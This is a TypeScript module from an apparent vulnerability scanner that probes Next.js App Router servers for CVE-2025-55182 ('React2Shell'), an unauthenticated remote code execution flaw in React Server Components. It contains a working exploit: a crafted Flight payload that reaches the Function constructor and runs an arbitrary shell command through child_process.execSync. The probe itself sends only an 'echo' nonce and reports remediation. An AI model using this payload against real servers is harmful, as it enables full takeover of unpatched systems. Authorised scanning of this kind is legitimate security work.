/**
 * React2Shell (CVE-2025-55182) probe — unauthenticated RCE in React Server
 * Components (React 19 / Next.js App Router).
 *
 * A crafted Flight-protocol multipart body resolves a prototype chain to the
 * Function constructor and calls it with attacker-controlled code before any
 * Server Action is validated. We run `echo <nonce>` on the server and read the
 * resulting output back from the RSC error `digest` — an unambiguous,
 * nonce-correlated proof of code execution.
 *
 * Read-only and bounded: one POST request after a cheap Next.js fingerprint.
 * Reference: msanft/CVE-2025-55182 (public PoC).
 */

import { randomBytes } from "node:crypto";
import type { FindingInput } from "../types";
import { pace, withNet, type NetContext } from "./net-options";

const UA = "PARASIITE-Scanner/1.0 (+authorized scan)";
const TIMEOUT_MS = 12_000;
const MAX_BODY = 16_000;

export type React2ShellAttempt = {
  status: number;
  body: string;
  digest: string | null;
  elapsedMs: number;
};

/** Code that runs `command`, then throws a NEXT_REDIRECT whose digest carries the output. */
export function react2shellPrefix(command: string): string {
  return (
    "var res = process.mainModule.require('child_process').execSync(" +
    JSON.stringify(command) +
    ",{timeout:5000}).toString().trim(); throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`${res}`});"
  );
}

/** The crafted chunk 0 that resolves to the Function constructor call gadget. */
export function buildReact2ShellChunk(command: string): Record<string, unknown> {
  return {
    then: "$1:__proto__:then",
    status: "resolved_model",
    reason: -1,
    value: '{"then": "$B0"}',
    _response: {
      _prefix: react2shellPrefix(command),
      _formData: { get: "$1:constructor:constructor" },
    },
  };
}

/** Pull the `"digest":"..."` value out of a text/x-component response body. */
export function extractReact2ShellDigest(body: string): string | null {
  const m = body.match(/"digest":"((?:[^"\\]|\\.)*)"/);
  if (!m) return null;
  try {
    return JSON.parse(`"${m[1]}"`) as string;
  } catch {
    return m[1] ?? null;
  }
}

/** Send the exploit request. Returns the response digest (the command output). */
export async function sendReact2Shell(
  url: string,
  command: string,
  ctx?: NetContext
): Promise<React2ShellAttempt> {
  const started = Date.now();
  const fd = new FormData();
  fd.append("0", JSON.stringify(buildReact2ShellChunk(command)));
  fd.append("1", '"$@0"');
  if (ctx) await pace(ctx);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), TIMEOUT_MS);
  try {
    const res = await fetch(
      url,
      withNet(ctx, {
        method: "POST",
        headers: { "Next-Action": "x", "User-Agent": UA },
        body: fd,
        redirect: "follow",
        signal: controller.signal,
      })
    );
    const body = (await res.text().catch(() => "")).slice(0, MAX_BODY);
    return { status: res.status, body, digest: extractReact2ShellDigest(body), elapsedMs: Date.now() - started };
  } catch {
    return { status: 0, body: "", digest: null, elapsedMs: Date.now() - started };
  } finally {
    clearTimeout(timer);
  }
}

/** Cheap gate: does the page look like a Next.js App Router app (RSC)? */
export function looksLikeNextAppRouter(html: string): boolean {
  return /self\.__next_f|__next_f\.push|_next\/static\//i.test(html);
}

export async function probeReact2Shell(
  target: URL,
  html: string,
  ctx?: NetContext
): Promise<{ evidenceLines: string[]; findings: FindingInput[] } | null> {
  if (!looksLikeNextAppRouter(html)) return null;
  const nonce = `r2s${randomBytes(6).toString("hex")}`;
  const marker = `R2S-${nonce}`;
  const attempt = await sendReact2Shell(target.toString(), `echo ${marker}`, ctx);
  if (attempt.digest && attempt.digest.includes(marker)) {
    return {
      evidenceLines: [
        `React2Shell (CVE-2025-55182): RCE CONFIRMED — command output "${attempt.digest.slice(0, 120)}" returned in the RSC digest (HTTP ${attempt.status}, ${attempt.elapsedMs}ms).`,
      ],
      findings: [
        {
          title: "React2Shell (CVE-2025-55182): unauthenticated RCE in React Server Components / Next.js",
          severity: "CRITICAL",
          category: "RCE / React Server Components",
          description:
            "A crafted React Flight payload triggered unsafe deserialization in the React Server Components endpoint and ran an operating-system command on the server (echo nonce returned in the error digest). " +
            "Affects Next.js App Router 15.x/16.x (and canary 14.3+) with react-server-dom-* 19.0.0–19.2.0.",
          evidence:
            `POST ${target.toString()} (Next-Action: x, multipart/form-data)\n` +
            `Command output returned in RSC digest: ${attempt.digest.slice(0, 300)}\n` +
            `Nonce marker: ${marker}`,
          remediation:
            "Upgrade React to 19.0.1 / 19.1.2 / 19.2.1+ and Next.js to 15.0.5 / 15.1.9 / 15.2.6 / 15.3.6 / 15.4.8 / 15.5.7 / 16.0.7 (or later).",
          references: [
            "https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components",
            "https://github.com/msanft/CVE-2025-55182",
          ],
        },
      ],
    };
  }
  return {
    evidenceLines: [
      `React2Shell: Next.js/RSC page detected; payload sent (HTTP ${attempt.status || "no response"}) — no command digest returned (patched or RSC disabled).`,
    ],
    findings: [],
  };
}
